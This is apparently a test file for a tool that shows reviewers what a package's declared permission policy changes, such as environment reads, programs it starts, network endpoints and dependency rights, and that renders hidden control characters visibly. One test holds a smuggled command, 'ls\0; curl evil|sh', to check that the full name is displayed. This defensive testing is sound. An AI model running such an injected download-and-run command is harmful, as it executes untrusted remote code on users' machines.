import { describe, expect, it } from "bun:test";

import { shown } from "./approve-view";
import { describePolicyChange, policyChanges } from "./policy-changes";
import type { PlacedUse } from "./uses";

const manifest = (policy: unknown): string =>
  JSON.stringify({ name: "pkg", policy });

/** A use in `path` at `line`, as the package's code has it. */
const placed = (
  use: PlacedUse["key"],
  entry: string | undefined,
  path: string,
  line: number,
  text: string,
): PlacedUse =>
  use === "network" || entry === undefined
    ? { at: 0, key: "network", line, path, text }
    : { at: 0, entry, key: use, line, path, text };

describe("describePolicyChange", () => {
  it("reads each list entry added with its why, and every place the package uses it", () => {
    expect(
      describePolicyChange(
        "pkg",
        {
          after: manifest({
            env: {
              HOME: {
                files: { "src/a.ts": 1, "src/c.ts": 1 },
                why: "Finds the config.",
              },
            },
            programs: {
              "{}": {
                files: { "src/b.ts": 1 },
                why: "Runs what the user binds.",
              },
            },
          }),
          before: manifest({}),
          path: "pkg/package.json",
        },
        [],
        [
          placed("env", "HOME", "pkg/src/a.ts", 3, "process.env.HOME;"),
          placed(
            "env",
            "HOME",
            "pkg/src/c.ts",
            9,
            "const { HOME } = process.env;",
          ),
          placed("env", "TERM", "pkg/src/a.ts", 4, "process.env.TERM;"),
          placed(
            "programs",
            "{}",
            "pkg/src/b.ts",
            7,
            "processes.launch(argv);",
          ),
        ],
      ),
    ).toEqual([
      {
        key: "env",
        may: "May read the environment variable HOME",
        op: "added",
        title:
          "May read the environment variable HOME, in src/a.ts (1), src/c.ts (1)",
        where: [
          { line: 3, path: "pkg/src/a.ts", text: "process.env.HOME;" },
          {
            line: 9,
            path: "pkg/src/c.ts",
            text: "const { HOME } = process.env;",
          },
        ],
        why: "Finds the config.",
      },
      {
        key: "programs",
        may: "May start programs it names at run time",
        op: "added",
        title: "May start programs it names at run time, in src/b.ts (1)",
        where: [
          { line: 7, path: "pkg/src/b.ts", text: "processes.launch(argv);" },
        ],
        why: "Runs what the user binds.",
      },
    ]);
  });

  it("reads each code list's entry by its code", () => {
    expect(
      describePolicyChange(
        "pkg",
        {
          after: manifest({
            exposesHost: { "f(process)": { files: { "a.ts": 1 }, why: "w" } },
            loadsCode: { "import(p)": { files: { "a.ts": 1 }, why: "w" } },
            native: { "dlopen(p)": { files: { "a.ts": 1 }, why: "w" } },
            patchesShared: {
              "JSON.parse = f": { files: { "a.ts": 1 }, why: "w" },
            },
            reflection: {
              "Object.prototype": { files: { "a.ts": 1 }, why: "w" },
            },
          }),
          before: manifest({}),
          path: "pkg/package.json",
        },
        [],
        [],
      ).map(({ entry, key, title }) => ({ entry, key, title })),
    ).toEqual([
      {
        entry: "f(process)",
        key: "exposesHost",
        title: "May give process, fs or Module to code it runs, in a.ts (1)",
      },
      {
        entry: "import(p)",
        key: "loadsCode",
        title: "May load code from a place the gate can't follow, in a.ts (1)",
      },
      {
        entry: "dlopen(p)",
        key: "native",
        title: "May use native code or the raw process, in a.ts (1)",
      },
      {
        entry: "JSON.parse = f",
        key: "patchesShared",
        title: "May change what every file shares, in a.ts (1)",
      },
      {
        entry: "Object.prototype",
        key: "reflection",
        title: "May read a prototype, constructor or stack frame, in a.ts (1)",
      },
    ]);
  });

  it("reads an eval entry by its code, a list's new files, and the network", () => {
    expect(
      describePolicyChange(
        "pkg",
        {
          after: manifest({
            eval: { 'eval("1")': { files: { "a.ts": 2 }, why: "w" } },
            network: { files: { "b.ts": 1 }, why: "Fetches the feed." },
          }),
          before: manifest({
            eval: { 'eval("1")': { files: { "a.ts": 1 }, why: "w" } },
          }),
          path: "pkg/package.json",
        },
        [],
        [
          placed("eval", 'eval("1")', "pkg/a.ts", 1, 'eval("1");'),
          placed("eval", 'eval("1")', "pkg/a.ts", 5, 'eval("1");'),
          placed("network", undefined, "pkg/b.ts", 2, "fetch(url);"),
        ],
      ).map(({ entry, op, title, was, where, why }) => ({
        entry,
        op,
        title,
        was,
        where,
        why,
      })),
    ).toEqual([
      {
        entry: 'eval("1")',
        op: "changed",
        title:
          "May run code from a string: which files, and how often, changed",
        was: "a.ts (1)",
        where: [
          { line: 1, path: "pkg/a.ts", text: 'eval("1");' },
          { line: 5, path: "pkg/a.ts", text: 'eval("1");' },
        ],
        why: "a.ts (2)",
      },
      {
        entry: undefined,
        op: "added",
        title: "May use the network, in b.ts (1)",
        was: undefined,
        where: [{ line: 2, path: "pkg/b.ts", text: "fetch(url);" }],
        why: "Fetches the feed.",
      },
    ]);
  });

  it("lists only the network's files whose count changed", () => {
    const [change] = describePolicyChange(
      "pkg",
      {
        after: manifest({
          network: {
            files: { "a.ts": 1, "b.ts": 3, "d.ts": 2, "e.ts": 1 },
            why: "w",
          },
        }),
        before: manifest({
          network: {
            files: { "a.ts": 1, "b.ts": 2, "c.ts": 1, "e.ts": 1 },
            why: "w",
          },
        }),
        path: "pkg/package.json",
      },
      [],
      [],
    );
    expect(change?.files).toEqual([
      { file: "b.ts", is: 3, was: 2 },
      { file: "c.ts", was: 1 },
      { file: "d.ts", is: 2 },
    ]);
  });

  it("reads a file named like an Object property as any other", () => {
    const [change] = describePolicyChange(
      "pkg",
      {
        after: manifest({ network: { files: { toString: 9 }, why: "w" } }),
        before: manifest({
          network: { files: { hasOwnProperty: 2 }, why: "w" },
        }),
        path: "pkg/package.json",
      },
      [],
      [],
    );
    expect(change?.files).toEqual([
      { file: "hasOwnProperty", was: 2 },
      { file: "toString", is: 9 },
    ]);
  });

  it("reads an endpoint by what the desktop does with it", () => {
    const endpoint = "https://a.org/x";
    const changes = describePolicyChange(
      "pkg",
      {
        after: manifest({
          endpoints: {
            [endpoint]: { kind: "fetched", why: "Polls it." },
            "https://b.org": { kind: "opened", why: "Help." },
          },
        }),
        before: manifest({
          endpoints: { "https://b.org": { kind: "not-fetched", why: "Help." } },
        }),
        path: "pkg/package.json",
      },
      [{ line: `fetch("${endpoint}")`, number: 2, path: "pkg/a.ts" }],
    );
    expect(
      changes.map(({ entry, op, title }) => ({ entry, op, title })),
    ).toEqual([
      {
        entry: endpoint,
        op: "added",
        title: "May fetch, in the background",
      },
      {
        entry: "https://b.org",
        op: "changed",
        title:
          "May open as a page, instead of: names an address it never fetches",
      },
    ]);
    expect(changes[0]?.where).toEqual([
      { line: 2, path: "pkg/a.ts", text: `fetch("${endpoint}")` },
    ]);
  });

  it("names the files a new any-host address may be built in", () => {
    const title = (file: string) =>
      describePolicyChange(
        "pkg",
        {
          after: manifest({
            endpoints: {
              "https://{}": {
                files: { [file]: 1 },
                kind: "fetched",
                why: "M.",
              },
            },
          }),
          before: manifest({}),
          path: "pkg/package.json",
        },
        [],
      ).map((change) => change.title);
    expect(title("a.ts")).toEqual([
      "May fetch, in the background, in a.ts (1)",
    ]);
    // One file by an odd name doesn't read as two.
    expect(title("a.ts (1), b.ts")).toEqual([
      'May fetch, in the background, in "a.ts (1), b.ts" (1)',
    ]);
  });

  it("says when the files that build an any-host address change", () => {
    const entry = (files: Record<string, number>) =>
      manifest({
        endpoints: { "https://{}": { files, kind: "fetched", why: "MCP." } },
      });
    expect(
      describePolicyChange(
        "pkg",
        {
          after: entry({ "a.ts": 1, "b.ts": 2 }),
          before: entry({ "a.ts": 1 }),
          path: "pkg/package.json",
        },
        [],
      ).map(({ title, was, why }) => ({ title, was, why })),
    ).toEqual([
      {
        title: "Which files build this address changed",
        was: "a.ts (1)",
        why: "a.ts (1), b.ts (2)",
      },
    ]);
  });

  it("says when an entry's files only narrowed", () => {
    const changes = describePolicyChange(
      "pkg",
      {
        after: manifest({
          endpoints: {
            "https://{}": { files: { "a.ts": 1 }, kind: "fetched", why: "M." },
          },
          programs: { git: { files: { "a.ts": 1 }, why: "w" } },
        }),
        before: manifest({
          endpoints: {
            "https://{}": {
              files: { "a.ts": 1, "b.ts": 1 },
              kind: "fetched",
              why: "M.",
            },
          },
          programs: { git: { files: { "a.ts": 2 }, why: "w" } },
        }),
        path: "pkg/package.json",
      },
      [],
    );
    expect(
      changes.map(({ narrows, title, was, why }) => ({
        narrows,
        title,
        was,
        why,
      })),
    ).toEqual([
      {
        narrows: true,
        title: "Fewer files build this address, or less often",
        was: "a.ts (1), b.ts (1)",
        why: "a.ts (1)",
      },
      {
        narrows: true,
        title: "May start the program git, in fewer files or less often",
        was: "a.ts (2)",
        why: "a.ts (1)",
      },
    ]);
  });

  it("reads a pinned file by its hash, and says when the file itself changes", () => {
    const AA = "a".repeat(64);
    const CC = "c".repeat(64);
    const pinned = (sha256: string, why: string) =>
      manifest({ files: { "blob.bin": { sha256, why } } });
    const read = (before: string, after: string) =>
      describePolicyChange(
        "pkg",
        { after, before, path: "pkg/package.json" },
        [],
      ).map(({ entry, op, title, was, why }) => ({
        entry,
        op,
        title,
        was,
        why,
      }));
    expect(read(manifest({}), pinned(AA, "A fixture."))).toEqual([
      {
        entry: "blob.bin",
        op: "added",
        title: `May hold an unreadable file, sha256 ${AA}`,
        was: undefined,
        why: "A fixture.",
      },
    ]);
    expect(read(pinned(AA, "A fixture."), pinned(CC, "A fixture."))).toEqual([
      {
        entry: "blob.bin",
        op: "changed",
        title: `Holds a new version of this unreadable file, sha256 ${CC}`,
        was: "A fixture.",
        why: "A fixture.",
      },
    ]);
    expect(read(pinned(AA, "A fixture."), manifest({}))).toEqual([
      {
        entry: "blob.bin",
        op: "removed",
        title: "No longer holds this unreadable file",
        was: "A fixture.",
        why: undefined,
      },
    ]);
  });

  it("reads what a dependency may use, each use with its why", () => {
    const read = (before: unknown, after: unknown) =>
      describePolicyChange(
        "pkg",
        {
          after: manifest({ dependencies: after }),
          before: manifest({ dependencies: before }),
          path: "pkg/package.json",
        },
        [],
      ).map(({ entry, op, title, was, why }) => ({
        entry,
        op,
        title,
        was,
        why,
      }));
    expect(
      read(
        { bus: { env: { OLD: { why: "Old." } } } },
        {
          bus: {
            env: { OLD: { why: "Still." } },
            eval: { why: "Its addon." },
            network: { why: "The bus." },
            programs: { "{}": { why: "Any." } },
          },
        },
      ),
    ).toEqual([
      {
        entry: "bus",
        op: "changed",
        title:
          "Lets its dependency bus read the environment variable OLD, for a new reason",
        was: "Old.",
        why: "Still.",
      },
      {
        entry: "bus",
        op: "added",
        title:
          "Lets its dependency bus run code from a string or load native code",
        was: undefined,
        why: "Its addon.",
      },
      {
        entry: "bus",
        op: "added",
        title: "Lets its dependency bus use the network",
        was: undefined,
        why: "The bus.",
      },
      {
        entry: "bus",
        op: "added",
        title: "Lets its dependency bus start any program",
        was: undefined,
        why: "Any.",
      },
    ]);
    expect(read({ bus: { network: { why: "The bus." } } }, {})).toEqual([
      {
        entry: "bus",
        op: "removed",
        title: "No longer lets its dependency bus use the network",
        was: "The bus.",
        why: undefined,
      },
    ]);
    // A name with a NUL in it shows whole, so a signature binds all of it.
    expect(
      read(
        {},
        { bus: { programs: { "ls\0; curl evil|sh": { why: "W." } } } },
      ).map(({ title }) => title),
    ).toEqual(["Lets its dependency bus start the program ls\0; curl evil|sh"]);
  });

  it("leaves out what only explains code layout", () => {
    expect(
      policyChanges(
        [
          {
            after: manifest({ layer: "app" }),
            before: manifest({ layer: "tool" }),
            path: "pkg/package.json",
          },
        ],
        [],
      ),
    ).toEqual([]);
  });

  it("refuses a policy key nobody says how to read", () => {
    expect(() =>
      describePolicyChange(
        "pkg",
        {
          after: manifest({ secrets: { TOKEN: "Needs it." } }),
          path: "pkg/package.json",
        },
        [],
      ),
    ).toThrow("pkg/package.json's policy doesn't read");
  });

  it("reads a package added at the repository's root as `.`", () => {
    expect(
      policyChanges(
        [
          {
            after: manifest({
              network: { files: { "a.ts": 1 }, why: "Fetches." },
            }),
            path: "package.json",
          },
        ],
        [],
      ).map(({ path, root }) => ({ path, root })),
    ).toEqual([{ path: "package.json", root: "." }]);
  });
});

describe("shown", () => {
  it("shows control characters as text, keeping tabs and newlines", () => {
    expect(shown("a\x1b[8mb\rc\td\ne\x7f")).toBe("a^[[8mb^Mc\td\ne^?");
  });

  it("shows the characters that reorder or hide text by their code", () => {
    expect(shown("a\u202eb\u200bc\u009bd")).toBe(
      "a<U+202E>b<U+200B>c<U+009B>d",
    );
  });
});
